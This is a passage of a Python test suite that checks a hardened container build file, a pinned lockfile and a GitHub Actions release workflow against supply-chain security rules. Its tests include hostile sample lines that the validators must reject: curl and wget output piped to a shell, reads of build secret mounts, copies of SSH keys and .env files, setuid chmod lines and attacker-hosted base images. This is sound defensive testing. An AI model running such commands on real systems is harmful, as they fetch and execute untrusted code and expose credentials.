    unexpected = sorted(str(k) for k in trigger_keys - _EXPECTED_WORKFLOW_EVENTS)
    if unexpected:
        errors.append(f"container workflow defines unexpected trigger events: {unexpected!r}")
    missing = sorted(_EXPECTED_WORKFLOW_EVENTS - trigger_keys)
    if missing:
        errors.append(f"container workflow missing required trigger events: {missing!r}")

    push_cfg = on_cfg.get("push")
    if isinstance(push_cfg, dict):
        push_keys = set(push_cfg.keys())
        unexpected_push = sorted(str(k) for k in push_keys - _EXPECTED_PUSH_KEYS)
        if unexpected_push:
            errors.append(f"on.push defines unexpected keys: {unexpected_push!r}")
        missing_push = sorted(_EXPECTED_PUSH_KEYS - push_keys)
        if missing_push:
            errors.append(f"on.push missing required keys: {missing_push!r}")
        if push_cfg.get("branches") != ["main"]:
            errors.append("on.push.branches must be ['main']")
        if push_cfg.get("tags") != ["v*"]:
            errors.append("on.push.tags must be ['v*']")
        if push_cfg.get("paths") != _EXPECTED_WORKFLOW_PATHS:
            errors.append(f"on.push.paths must match {_EXPECTED_WORKFLOW_PATHS!r}")
    elif "push" in on_cfg:
        errors.append("on.push must be a mapping with branches, tags, and paths")

    pr_cfg = on_cfg.get("pull_request")
    if isinstance(pr_cfg, dict):
        pr_keys = set(pr_cfg.keys())
        unexpected_pr = sorted(str(k) for k in pr_keys - _EXPECTED_PR_KEYS)
        if unexpected_pr:
            errors.append(f"on.pull_request defines unexpected keys: {unexpected_pr!r}")
        missing_pr = sorted(_EXPECTED_PR_KEYS - pr_keys)
        if missing_pr:
            errors.append(f"on.pull_request missing required keys: {missing_pr!r}")
        if pr_cfg.get("paths") != _EXPECTED_WORKFLOW_PATHS:
            errors.append(f"on.pull_request.paths must match {_EXPECTED_WORKFLOW_PATHS!r}")
    elif "pull_request" in on_cfg:
        errors.append("on.pull_request must be a mapping with paths")

    if (
        "workflow_dispatch" in on_cfg
        and on_cfg["workflow_dispatch"] is not None
        and not isinstance(on_cfg["workflow_dispatch"], dict)
    ):
        errors.append("on.workflow_dispatch must be empty or a mapping")


def validate_container_workflow(text: str) -> list[str]:
    """Validate the GYST container-release caller workflow against security and parity rules."""
    errors: list[str] = []
    if _EM_DASH in text:
        errors.append("container workflow contains forbidden em dash")
    if "secrets: inherit" in text:
        errors.append("container workflow must not use secrets: inherit")
    if "pull_request_target" in text:
        errors.append("container workflow must not trigger on pull_request_target")
    try:
        doc: Any = _load_workflow_yaml(text)
    except yaml.YAMLError as exc:
        return [f"container workflow YAML parse error: {exc}"]
    if not isinstance(doc, dict):
        return ["container workflow is not a YAML mapping"]
    _validate_workflow_triggers(doc, errors)
    if doc.get("permissions") != {"contents": "read"}:
        errors.append("top-level permissions must be contents: read")
    jobs = doc.get("jobs")
    if not isinstance(jobs, dict) or "worker-base" not in jobs:
        return [*errors, "missing worker-base job"]
    job = jobs["worker-base"]
    uses = str(job.get("uses", ""))
    uses_match = _GYST_CONTAINER_USES_RE.fullmatch(uses)
    if not uses_match:
        errors.append(f"worker-base must pin GYST container-release.yml by 40-hex SHA: {uses!r}")
    pinned_lines = [m for line in text.splitlines() if (m := _GYST_CONTAINER_LINE_RE.match(line))]
    if len(pinned_lines) != 1 or (uses_match and pinned_lines[0].group("sha") != uses_match.group("sha")):
        errors.append("worker-base uses line must pin GYST container-release.yml by 40-hex SHA with # vX.Y.Z comment")
    if job.get("permissions") != _REQUIRED_WORKFLOW_PERMS:
        errors.append("worker-base job permissions do not match exact GYST container-release grants")
    inputs = job.get("with") or {}
    if inputs.get("dockerfile") != "packaging/podman/Containerfile.worker-base":
        errors.append("dockerfile input must point to packaging/podman/Containerfile.worker-base")
    if inputs.get("context") != "packaging/podman":
        errors.append("context input must point to packaging/podman")
    if inputs.get("egress-policy") != "block":
        errors.append("egress-policy must be block")
    for bool_flag in ("hadolint", "require-non-root", "probe-read-only", "trivy", "sign", "sbom", "provenance"):
        if inputs.get(bool_flag) is not True:
            errors.append(f"workflow input {bool_flag} must be true")
    if inputs.get("platforms") != "linux/amd64,linux/arm64":
        errors.append("platforms must be linux/amd64,linux/arm64")
    if inputs.get("hadolint-args") != "--failure-threshold warning":
        errors.append("hadolint-args must be '--failure-threshold warning'")
    if inputs.get("trivy-severity") != "CRITICAL,HIGH":
        errors.append("trivy-severity must be 'CRITICAL,HIGH'")
    if str(inputs.get("trivy-exit-code", "")) != "1":
        errors.append("trivy-exit-code must be 1")
    push_expr = str(inputs.get("push", "")).strip()
    if push_expr != _EXPECTED_PUSH_EXPR:
        errors.append(f"push input must be exact tag-push expression {_EXPECTED_PUSH_EXPR!r}")
    if "allowed-publish-events" in inputs and str(inputs["allowed-publish-events"]).strip() != "push":
        errors.append("allowed-publish-events must remain unset or 'push'")
    if "require-tag-ref" in inputs and inputs["require-tag-ref"] is not True:
        errors.append("require-tag-ref must remain unset or true")
    for forbidden_true in (
        "allow-unsigned-publish",
        "hadolint-continue-on-error",
        "skip-secret-scan-in-site-packages",
        "dockerhub",
        "allow-self-hosted",
    ):
        if forbidden_true in inputs and inputs[forbidden_true] is not False:
            errors.append(f"workflow input {forbidden_true} must not be enabled")
    for cmd_key in ("probe-command", "docker-test-command"):
        val = str(inputs.get(cmd_key, ""))
        if not val.strip():
            errors.append(f"{cmd_key} must be non-empty")
        if "${{" in val:
            errors.append(f"{cmd_key} must not contain GitHub Actions expression interpolation")
    if str(inputs.get("probe-command", "")).strip() != _EXPECTED_PROBE_CMD:
        errors.append(f"probe-command must match {_EXPECTED_PROBE_CMD!r}")
    test_cmd = str(inputs.get("docker-test-command", "")).strip()
    if test_cmd != _EXPECTED_DOCKER_TEST_COMMAND:
        errors.append("docker-test-command must match the verified read-only and root setuid probe script")
    return errors


# ---------------------------------------------------------------------------
# Live repository artifact tests
# ---------------------------------------------------------------------------


def test_worker_containerfile_passes_all_security_invariants() -> None:
    assert CONTAINERFILE.is_file(), "packaging/podman/Containerfile.worker-base missing"
    assert validate_containerfile(CONTAINERFILE.read_text(encoding="utf-8")) == []


def test_worker_containerfile_base_image_accepted_by_podman_config(tmp_path: Path) -> None:
    instructions = parse_instructions(CONTAINERFILE.read_text(encoding="utf-8"))
    from_refs = [_extract_from_ref(i) for i in instructions if i.keyword == "FROM"]
    assert len(from_refs) >= 2, "expected multi-stage build"
    for ref in from_refs:
        name_and_tag, digest = ref.split("@", 1)
        repo_name = name_and_tag.rsplit(":", 1)[0]
        cfg = podman.PodmanConfig(image=f"{repo_name}@{digest}", worktree=tmp_path, require_digest=True)
        assert cfg.image.endswith(f"@{digest}")


def test_worker_lockfile_is_hash_locked_and_matches_dev_lock() -> None:
    assert WORKER_LOCK.is_file(), "packaging/podman/requirements-worker.lock missing"
    errors = validate_worker_lock(
        WORKER_LOCK.read_text(encoding="utf-8"),
        DEV_LOCK.read_text(encoding="utf-8"),
    )
    assert errors == []


def test_container_workflow_passes_gyst_security_invariants() -> None:
    assert WORKFLOW.is_file(), ".github/workflows/container-worker.yml missing"
    assert validate_container_workflow(WORKFLOW.read_text(encoding="utf-8")) == []


def test_packaging_readme_has_no_em_dash_and_documents_contract() -> None:
    assert README.is_file(), "packaging/podman/README.md missing"
    text = README.read_text(encoding="utf-8")
    assert _EM_DASH not in text
    for needle in (
        "ENTRYPOINT []",
        "10001:10001",
        "--read-only",
        "--network=none",
        "cosign verify",
        "7-day",
        "IMAGE_OWNER=",
        "WORKFLOW_OWNER=",
        r'IDENTITY_RE="^https://github\.com/${WORKFLOW_OWNER}/git-your-ship-together/',
        '--owner "$IMAGE_OWNER"',
    ):
        assert needle in text


# ---------------------------------------------------------------------------
# Revert-proof & hostile input tests (must go red when any guard is weakened)
# ---------------------------------------------------------------------------


def _good_containerfile() -> str:
    return CONTAINERFILE.read_text(encoding="utf-8")


@pytest.mark.parametrize(
    ("replacement", "expected"),
    [
        ("FROM docker.io/library/python:3.12.15-slim-trixie AS builder", "immutable @sha256"),
        ("FROM docker.io/library/python:latest AS builder", "immutable @sha256"),
        (
            "FROM docker.io/library/python:latest@sha256:" + "a" * 64 + " AS builder",
            ":latest",
        ),
        ("FROM docker.io/library/python:3.12.15-slim-trixie@sha256:abcd AS builder", "immutable @sha256"),
        (
            "FROM docker.io/library/python:3.12.15-slim-trixie@sha256:" + "A" * 64 + " AS builder",
            "immutable @sha256",
        ),
        ("FROM ${BASE_IMAGE} AS builder", "variable interpolation"),
    ],
)
def test_rejects_unpinned_or_floating_from(replacement: str, expected: str) -> None:
    base = _good_containerfile()
    original_from = next(line for line in base.splitlines() if line.startswith("FROM ") and "AS builder" in line)
    mutated = base.replace(original_from, replacement, 1)
    errors = validate_containerfile(mutated)
    assert any(expected in err for err in errors), errors


def test_rejects_unpinned_final_stage_even_when_builder_is_pinned() -> None:
    base = _good_containerfile()
    final_from = next(line for line in base.splitlines() if line.startswith("FROM ") and "AS builder" not in line)
    mutated = base.replace(final_from, "FROM docker.io/library/python:3.12.15-slim-trixie", 1)
    errors = validate_containerfile(mutated)
    assert any("immutable @sha256" in err for err in errors), errors


@pytest.mark.parametrize(
    "bad_entrypoint",
    [
        "",
        'ENTRYPOINT ["python3"]',
        "ENTRYPOINT /bin/sh -c",
        'ENTRYPOINT ["python3", "-I"]',
    ],
)
def test_rejects_missing_or_non_empty_entrypoint(bad_entrypoint: str) -> None:
    mutated = _good_containerfile().replace("ENTRYPOINT []", bad_entrypoint, 1)
    errors = validate_containerfile(mutated)
    assert any("ENTRYPOINT" in err for err in errors), errors


@pytest.mark.parametrize(
    "bad_user",
    [
        "",
        "USER root",
        "USER 0:0",
        "USER 0:10001",
        "USER 10001:0",
        "USER worker",
        "USER 10001",
        "USER 65534:65534",
        "USER ${WORKER_UID}:10001",
    ],
)
def test_rejects_root_or_non_numeric_user(bad_user: str) -> None:
    mutated = _good_containerfile().replace("USER 10001:10001", bad_user, 1)
    errors = validate_containerfile(mutated)
    assert any("USER" in err for err in errors), errors


def test_rejects_user_only_in_builder_stage() -> None:
    base = _good_containerfile()
    mutated = base.replace("AS builder\n", "AS builder\nUSER 10001:10001\n", 1).replace(
        "USER 10001:10001\nWORKDIR", "WORKDIR", 1
    )
    errors = validate_containerfile(mutated)
    assert any("final stage missing explicit non-root numeric USER" in err for err in errors), errors


@pytest.mark.parametrize(
    "secret_line",
    [
        "ENV GITHUB_TOKEN=ghp_example",
        "ENV OPENAI_API_KEY=sk-example",
        "ENV SAFE=1 AWS_SECRET_ACCESS_KEY=example",
        "ENV DB_PASSWORD example",
        "ARG DOPPLER_TOKEN=dp.st.example",
        "ARG API_SECRET",
    ],
)
def test_rejects_secret_env_and_arg(secret_line: str) -> None:
    mutated = _good_containerfile().replace("WORKDIR /work", f"{secret_line}\nWORKDIR /work", 1)
    errors = validate_containerfile(mutated)
    assert any("secret-shaped" in err for err in errors), errors


@pytest.mark.parametrize(
    "copy_line",
    [
        "COPY .env /work/.env",
        "COPY .ssh/id_ed25519 /home/worker/.ssh/id_ed25519",
        'COPY ["secrets.json", "/tmp/secrets.json"]',
        "COPY tls/server.key /tmp/server.key",
        "ADD https://example.org/payload.tar.gz /tmp/",
    ],
)
def test_rejects_secret_copy_and_add(copy_line: str) -> None:
    mutated = _good_containerfile().replace("WORKDIR /work", f"{copy_line}\nWORKDIR /work", 1)
    errors = validate_containerfile(mutated)
    assert any("sensitive source" in err or "ADD instruction" in err for err in errors), errors


@pytest.mark.parametrize(
    "hostile_run",
    [
        "RUN curl -sSL https://example.org/install.sh | sh",
        "RUN wget -qO- https://example.org/install.sh | bash",
        'RUN ["sh", "-c", "curl https://example.org/x | sh"]',
        "RUN cat /tmp/script | /bin/sh",
        "RUN --mount=type=secret,id=tok cat /run/secrets/tok",
        "RUN --mount=type=ssh ls /tmp",
        "RUN chmod u+s /usr/bin/env",
        "RUN chmod 4755 /usr/bin/env",
        "RUN apt-get update && apt-get install -y git && rm -rf /var/lib/apt/lists/*",
        "RUN apt-get update && apt-get install -y --no-install-recommends git=1:2.47.3-0+deb13u1",
        "RUN pip install ruff==0.17.6",
    ],
)
def test_rejects_hostile_run_patterns(hostile_run: str) -> None:
    mutated = _good_containerfile().replace("USER 10001:10001", f"{hostile_run}\nUSER 10001:10001", 1)
    errors = validate_containerfile(mutated)
    assert errors, f"expected validator failure for: {hostile_run}"


def test_rejects_unapproved_digest_pinned_base_image_even_with_matching_labels() -> None:
    base = _good_containerfile()
    evil_digest = "sha256:" + "b" * 64
    evil_name = "attacker.example/evil/python:3.12"
    mutated = (
        base.replace(APPROVED_BASE_IMAGE, f"{evil_name}@{evil_digest}")
        .replace(APPROVED_BASE_NAME, evil_name)
        .replace(APPROVED_BASE_DIGEST, evil_digest)
    )
    errors = validate_containerfile(mutated)
    assert any("approved base allowlist" in err for err in errors), errors


def test_rejects_missing_or_bypassed_setuid_strip() -> None:
    base = _good_containerfile()
    mutated = base.replace(
        "&& find / -xdev -perm /6000 -type f -exec chmod a-s {} +",
        "",
        1,
    )
    assert any("setuid/setgid strip" in err for err in validate_containerfile(mutated))

    post_copy_suid = base.replace(
        "USER 10001:10001",
        "COPY --from=builder --chmod=04755 /usr/bin/id /root/id\nUSER 10001:10001",
        1,
    )
    suid_errors = validate_containerfile(post_copy_suid)
    assert any("setuid/setgid mode" in err for err in suid_errors), suid_errors
    assert any("must follow every file-producing instruction" in err for err in suid_errors), suid_errors

    post_copy_symbolic_suid = base.replace(
        "COPY --from=builder --chown=0:0 /opt/venv /opt/venv",
        "COPY --from=builder --chmod=u=rws,go=rx /opt/venv /opt/venv",
        1,
    )
    assert any("setuid/setgid mode" in err for err in validate_containerfile(post_copy_symbolic_suid))

    trailing_cmd_after_strip = base.replace(
        "chmod a-s {} +",
        "chmod a-s {} + && touch /tmp/post-strip",
        1,
    )
    assert any("setuid/setgid strip" in err for err in validate_containerfile(trailing_cmd_after_strip))

    commented_out_strip = base.replace(
        "&& find / -xdev -perm /6000 -type f -exec chmod a-s {} +",
        "&& true # find / -xdev -perm /6000 -type f -exec chmod a-s {} +",
        1,
    )
    assert any("setuid/setgid strip" in err for err in validate_containerfile(commented_out_strip))

    or_true_strip = base.replace(
        "chmod a-s {} +",
        "chmod a-s {} + || true",
        1,
    )
    assert any("setuid/setgid strip" in err for err in validate_containerfile(or_true_strip))

    early_exit_before_strip = base.replace(
        "&& find / -xdev -perm /6000 -type f -exec chmod a-s {} +",
        "&& exit 0 && find / -xdev -perm /6000 -type f -exec chmod a-s {} +",
        1,
    )
    assert any("setuid/setgid strip" in err for err in validate_containerfile(early_exit_before_strip))

    post_copy_plain = base.replace(
        "USER 10001:10001",
        "COPY --from=builder /opt/venv /opt/extra\nUSER 10001:10001",
        1,
    )
    assert any("must follow every file-producing instruction" in err for err in validate_containerfile(post_copy_plain))

    post_run = base.replace(
        "USER 10001:10001",
        "RUN /usr/bin/true\nUSER 10001:10001",
        1,
    )
    assert any("must follow every file-producing instruction" in err for err in validate_containerfile(post_run))


@pytest.mark.parametrize(
    "copy_line",
    [
        "COPY --from=attacker/image:latest /bin/sh /tmp/sh",
        "COPY --from=docker.io/library/python:3.12 /usr/local/bin/python3 /tmp/py",
        "COPY --from=undeclared /opt/venv /opt/extra",
        "COPY --from=7 /opt/venv /opt/extra",
        "COPY --FROM=attacker/image:latest /bin/sh /tmp/sh",
        "COPY --chown=0:0\t--from=attacker/image:latest /bin/sh /tmp/sh",
    ],
)
def test_rejects_copy_from_undeclared_or_external_source(copy_line: str) -> None:
    mutated = _good_containerfile().replace("USER 10001:10001", f"{copy_line}\nUSER 10001:10001", 1)
    errors = validate_containerfile(mutated)
    assert any("not a declared local build stage" in err for err in errors), errors


@pytest.mark.parametrize(
    "copy_line",
    [
        "COPY --from=builder --from=attacker/evil:latest /opt/venv /opt/extra",
        "COPY --from=builder\t--from=attacker/evil:latest /opt/venv /opt/extra",
        "COPY --from=builder --from=builder /opt/venv /opt/extra",
    ],
)
def test_rejects_duplicate_copy_from_flags(copy_line: str) -> None:
    mutated = _good_containerfile().replace("USER 10001:10001", f"{copy_line}\nUSER 10001:10001", 1)
    errors = validate_containerfile(mutated)
    assert any("duplicate --from=" in err for err in errors), errors


def test_rejects_tab_separated_and_uppercase_copy_chmod() -> None:
    mutated = _good_containerfile().replace(
        "COPY --from=builder --chown=0:0 /opt/venv /opt/venv",
        "COPY --from=builder\t--CHMOD=04755 /opt/venv /opt/venv",
        1,
    )
    errors = validate_containerfile(mutated)
    assert any("setuid/setgid mode" in err for err in errors), errors


@pytest.mark.parametrize(
    ("run_line", "expected"),
    [
        (
            "RUN --mount=type=bind,from=attacker/evil:latest,source=/,target=/mnt ls /mnt",
            "not a declared local build stage",
        ),
        (
            "RUN --mount=from=attacker/evil:latest,source=/,target=/mnt ls /mnt",
            "not a declared local build stage",
        ),
        (
            "RUN --mount=type=cache,from=docker.io/library/alpine:3.20,source=/,target=/mnt ls /mnt",
            "not a declared local build stage",
        ),
        (
            "RUN --mount=type=bind,from=undeclared,source=/,target=/mnt ls /mnt",
            "not a declared local build stage",
        ),
        (
            "RUN --mount=type=bind,from=7,source=/,target=/mnt ls /mnt",
            "not a declared local build stage",
        ),
        (
            "RUN --mount=type=bind,from=attacker/evil:latest,source=/,target=/mnt\tls /mnt",
            "not a declared local build stage",
        ),
        (
            "RUN --mount=type=bind,from=builder,from=attacker/evil:latest,source=/,target=/mnt ls /mnt",
            "duplicate from=",
        ),
        (
            "RUN --mount=type=bind,from=builder,source=/opt,target=/mnt "
            "--mount=type=bind,from=attacker/evil:latest,source=/,target=/mnt2 ls /mnt",
            "not a declared local build stage",
        ),
        (
            "RUN --mount=TYPE=SECRET,id=tok\tcat /run/secrets/tok",
            "forbidden RUN mount type",
        ),
        (
            "RUN --mount=type=ssh ls /tmp",
            "forbidden RUN mount type",
        ),
        (
            "RUN --mount=type=unknown,target=/mnt ls /mnt",
            "forbidden RUN mount type",
        ),
        (
            "RUN --mount=type=,target=/mnt ls /mnt",
            "forbidden RUN mount type",
        ),
        (
            "RUN --mount=type=bind,type=secret,id=tok cat /run/secrets/tok",
            "duplicate type=",
        ),
        (
            "RUN --mount=type=$MOUNT_TYPE,id=tok cat /run/secrets/tok",
            "variable interpolation",
        ),
        (
            "RUN --mount=type=${MOUNT_TYPE},id=tok cat /run/secrets/tok",
            "variable interpolation",
        ),
        (
            "RUN --mount=type=${MOUNT_TYPE:-secret},id=tok cat /run/secrets/tok",
            "variable interpolation",
        ),
        (
            "RUN --mount=$MOUNT_SPEC cat /run/secrets/tok",
            "variable interpolation",
        ),
        (
            "RUN --mount=type=bind,from=$STAGE,source=/,target=/mnt ls /mnt",
            "variable interpolation",
        ),
        (
            "RUN --security=insecure ls /tmp",
            "forbidden RUN security mode",
        ),
        (
            "RUN --security=$SEC ls /tmp",
            "variable interpolation",
        ),
        (
            "RUN --network=host ls /tmp",
            "forbidden RUN network mode",
        ),
        (
            "RUN --network=$NET ls /tmp",
            "variable interpolation",
        ),
    ],
)
def test_rejects_hostile_buildkit_run_flags(run_line: str, expected: str) -> None:
    mutated = _good_containerfile().replace("USER 10001:10001", f"{run_line}\nUSER 10001:10001", 1)
    errors = validate_containerfile(mutated)
    assert any(expected in err for err in errors), errors


def test_rejects_arg_expanded_run_mount_in_builder_stage() -> None:
    mutated = _good_containerfile().replace(
        "AS builder\n",
        "AS builder\nARG MOUNT_TYPE=secret\nRUN --mount=type=$MOUNT_TYPE,id=tok cat /run/secrets/tok\n",
        1,
    )
    errors = validate_containerfile(mutated)
    assert any("variable interpolation" in err for err in errors), errors


@pytest.mark.parametrize(
    "copy_line",
    [
        "COPY --from=$STAGE /opt/venv /opt/extra",
        "COPY --from=${STAGE} /opt/venv /opt/extra",
        "COPY --from=builder --chmod=$MODE /opt/venv /opt/extra",
    ],
)
def test_rejects_variable_interpolation_in_copy_flags(copy_line: str) -> None:
    mutated = _good_containerfile().replace("USER 10001:10001", f"{copy_line}\nUSER 10001:10001", 1)
    errors = validate_containerfile(mutated)
    assert any("variable interpolation" in err for err in errors), errors


@pytest.mark.parametrize(
    "safe_mount",
    [
        "RUN --mount=type=bind,from=builder,source=/opt/venv,target=/mnt true",
        "RUN --mount=from=builder,source=/opt/venv,target=/mnt true",
        "RUN --mount=type=cache,target=/tmp/cache true",
        "RUN --mount=type=tmpfs,target=/tmp/scratch true",
    ],
)
def test_accepts_allowed_run_mount_types(safe_mount: str) -> None:
    mutated = _good_containerfile().replace(
        "COPY --from=builder --chown=0:0 /opt/venv /opt/venv",
        f"{safe_mount}\nCOPY --from=builder --chown=0:0 /opt/venv /opt/venv",
        1,
    )
    errors = validate_containerfile(mutated)
    assert not any("RUN --mount" in err or "RUN mount" in err for err in errors), errors


def test_rejects_python_m_pip_install_without_isolated_flag() -> None:
    base = _good_containerfile()
    assert "/opt/venv/bin/python -I -m pip install" in base
    mutated = base.replace("/opt/venv/bin/python -I -m pip install", "/opt/venv/bin/python -m pip install", 1)
    errors = validate_containerfile(mutated)
    assert any("-I isolated mode" in err for err in errors), errors


def test_accepts_copy_from_declared_stage_case_insensitive_and_numeric() -> None:
    base = _good_containerfile()
    for source in ("BUILDER", "0"):
        mutated = base.replace("--from=builder", f"--from={source}", 1)
        errors = validate_containerfile(mutated)
        assert not any("declared local build stage" in err for err in errors), (source, errors)


def test_rejects_missing_or_mismatched_oci_labels() -> None:
    base = _good_containerfile()
    missing = base.replace('org.opencontainers.image.licenses="Apache-2.0" \\', "", 1)
    assert any("org.opencontainers.image.licenses" in err for err in validate_containerfile(missing))
    mismatched = base.replace(
        'org.opencontainers.image.base.digest="sha256:a0f57064cbdcd6285fa45f51237ab0b35ea8ebaed06a1f5973e89e19dfb86704"',
        'org.opencontainers.image.base.digest="sha256:' + "0" * 64 + '"',
        1,
    )
    assert any("base.digest" in err for err in validate_containerfile(mismatched))


def test_rejects_escape_obfuscation_nul_and_volume() -> None:
    base = _good_containerfile()
    assert any("escape directive" in err for err in validate_containerfile("# escape=`\n" + base))
    assert any("NUL byte" in err for err in validate_containerfile(base + "\x00"))
    assert any("VOLUME" in err for err in validate_containerfile(base + "\nVOLUME /work\n"))


@pytest.mark.parametrize(
    ("bad_lock", "expected"),
    [
        ("ruff>=0.17.6\n", "not strictly pinned"),
        ("ruff==0.17.6\n", "no --hash=sha256"),
        ("--extra-index-url https://example.org/simple\nruff==0.17.6\n", "forbidden lockfile"),
        (
            "ruff==0.17.6 \\\n    --hash=sha256:" + "0" * 64 + "\n",
            "missing required package mypy",
        ),
    ],
)
def test_rejects_hostile_worker_lock(bad_lock: str, expected: str) -> None:
    dev_text = DEV_LOCK.read_text(encoding="utf-8")
    errors = validate_worker_lock(bad_lock, dev_text)
    assert any(expected in err for err in errors), errors


@pytest.mark.parametrize(
    ("target", "replacement", "expected"),
    [
        ("@b277b4832b81bd8c89caeb060c529d5f9bcf8ef0 # v1.44.0", "@main", "pin GYST"),
        (
            "@b277b4832b81bd8c89caeb060c529d5f9bcf8ef0 # v1.44.0",
            "@b277b4832b81bd8c89caeb060c529d5f9bcf8ef0",
            "# vX.Y.Z comment",
        ),
        ("egress-policy: block", "egress-policy: audit", "egress-policy must be block"),
        (
            "push: ${{ github.event_name == 'push' && startsWith(github.ref, 'refs/tags/v') }}",
            "push: true",
            "exact tag-push expression",
        ),
        (
            "push: ${{ github.event_name == 'push' && startsWith(github.ref, 'refs/tags/v') }}",
            "push: ${{ (github.event_name == 'push' && startsWith(github.ref, 'refs/tags/v')) "
            "|| github.event_name == 'workflow_dispatch' }}",
            "exact tag-push expression",
        ),
        (
            'trivy-severity: "CRITICAL,HIGH"',
            'trivy-severity: "LOW"',
            "trivy-severity must be 'CRITICAL,HIGH'",
        ),
        (
            'probe-command: "/usr/local/bin/python3 -I --version"',
            'probe-command: "${{ github.head_ref }}"',
            "expression interpolation",
        ),
        (
            '"$IMAGE" /usr/bin/find / -xdev -perm /6000 -type f)"',
            '"$IMAGE" /usr/bin/find / -xdev -perm /6000 -type f 2>/dev/null || true)"',
            "verified read-only and root setuid probe script",
        ),
        (
            "--user 0:0 \\",
            "--user 10001:10001 \\",
            "verified read-only and root setuid probe script",
        ),
        (
            "--cap-add=DAC_READ_SEARCH \\",
            "--cap-add=DAC_READ_SEARCH --cap-add=DAC_OVERRIDE \\",
            "verified read-only and root setuid probe script",
        ),
        (
            "--cap-add=DAC_READ_SEARCH \\",
            "--cap-add=DAC_OVERRIDE \\",
            "verified read-only and root setuid probe script",
        ),
        (
            "--user 0:0 \\\n          --read-only \\\n          --cap-drop=ALL \\\n",
            "--user 0:0 \\\n          --read-only \\\n",
            "verified read-only and root setuid probe script",
        ),
        (
            'suid="$(docker run --rm \\',
            'exit 0\n        suid="$(docker run --rm \\',
            "verified read-only and root setuid probe script",
        ),
        (
            'if "$py" -I -m pip --version >/dev/null 2>&1; then',
            "if false; then",
            "verified read-only and root setuid probe script",
        ),
        (
            'if "$py" -I -m ensurepip --version >/dev/null 2>&1; then',
            "if false; then",
            "verified read-only and root setuid probe script",
        ),
    ],
)
def test_rejects_weakened_container_workflow(target: str, replacement: str, expected: str) -> None:
    text = WORKFLOW.read_text(encoding="utf-8")
    assert target in text
    errors = validate_container_workflow(text.replace(target, replacement, 1))
    assert any(expected in err for err in errors), errors


def test_rejects_weakened_or_unsafe_workflow_triggers() -> None:
    raw = WORKFLOW.read_text(encoding="utf-8")

    def mutate(fn: Any) -> list[str]:
        doc = _load_workflow_yaml(raw)
        fn(doc)
        return validate_container_workflow(yaml.safe_dump(doc, sort_keys=False))

    assert any("missing required trigger events" in e for e in mutate(lambda d: d["on"].pop("push")))
    assert any("missing required trigger events" in e for e in mutate(lambda d: d["on"].pop("pull_request")))
    assert any("missing required trigger events" in e for e in mutate(lambda d: d["on"].pop("workflow_dispatch")))
    assert any("on.push.branches" in e for e in mutate(lambda d: d["on"]["push"].__setitem__("branches", ["dev"])))
    assert any("on.push.tags" in e for e in mutate(lambda d: d["on"]["push"].pop("tags")))
    assert any(
        "on.push.paths" in e
        for e in mutate(lambda d: d["on"]["push"].__setitem__("paths", [".github/workflows/container-worker.yml"]))
    )
    assert any(
        "on.push.paths" in e for e in mutate(lambda d: d["on"]["push"].__setitem__("paths", ["packaging/podman/**"]))
    )
    assert any(
        "on.pull_request.paths" in e
        for e in mutate(
            lambda d: d["on"]["pull_request"].__setitem__("paths", [".github/workflows/container-worker.yml"])
        )
    )
    assert any(
        "paths-ignore" in e
        for e in mutate(lambda d: d["on"]["push"].__setitem__("paths-ignore", ["packaging/podman/**"]))
    )
    assert any(
        "branches-ignore" in e for e in mutate(lambda d: d["on"]["push"].__setitem__("branches-ignore", ["main"]))
    )
    assert any(
        "paths-ignore" in e
        for e in mutate(lambda d: d["on"]["pull_request"].__setitem__("paths-ignore", ["packaging/podman/**"]))
    )
    assert any(
        "unexpected keys" in e and "types" in e
        for e in mutate(lambda d: d["on"]["pull_request"].__setitem__("types", ["closed"]))
    )
    assert any(
        "unexpected keys" in e and "branches" in e
        for e in mutate(lambda d: d["on"]["pull_request"].__setitem__("branches", ["release"]))
    )
    assert any(
        "workflow_run" in e for e in mutate(lambda d: d["on"].__setitem__("workflow_run", {"workflows": ["CI"]}))
    )
    assert any("pull_request_target" in e for e in mutate(lambda d: d["on"].__setitem__("pull_request_target", {})))


def test_rejects_loosened_publish_overrides_in_workflow() -> None:
    for key, bad_val, expected in (
        ("allowed-publish-events", "*", "allowed-publish-events"),
        ("require-tag-ref", False, "require-tag-ref"),
        ("allow-unsigned-publish", True, "allow-unsigned-publish"),
        ("hadolint-continue-on-error", True, "hadolint-continue-on-error"),
        ("skip-secret-scan-in-site-packages", True, "skip-secret-scan-in-site-packages"),
        ("dockerhub", True, "dockerhub"),
        ("allow-self-hosted", True, "allow-self-hosted"),
    ):
        doc = _load_workflow_yaml(WORKFLOW.read_text(encoding="utf-8"))
        doc["jobs"]["worker-base"]["with"][key] = bad_val
        mutated = yaml.safe_dump(doc, sort_keys=False)
        errors = validate_container_workflow(mutated)
        assert any(expected in err for err in errors), (key, errors)


@pytest.mark.parametrize(
    "flag",
    ["hadolint", "require-non-root", "probe-read-only", "trivy", "sign", "sbom", "provenance"],
)
def test_rejects_disabled_boolean_security_gates_in_workflow(flag: str) -> None:
    doc = _load_workflow_yaml(WORKFLOW.read_text(encoding="utf-8"))
    doc["jobs"]["worker-base"]["with"][flag] = False
    mutated = yaml.safe_dump(doc, sort_keys=False)
    errors = validate_container_workflow(mutated)
    assert any(f"workflow input {flag} must be true" in err for err in errors), errors
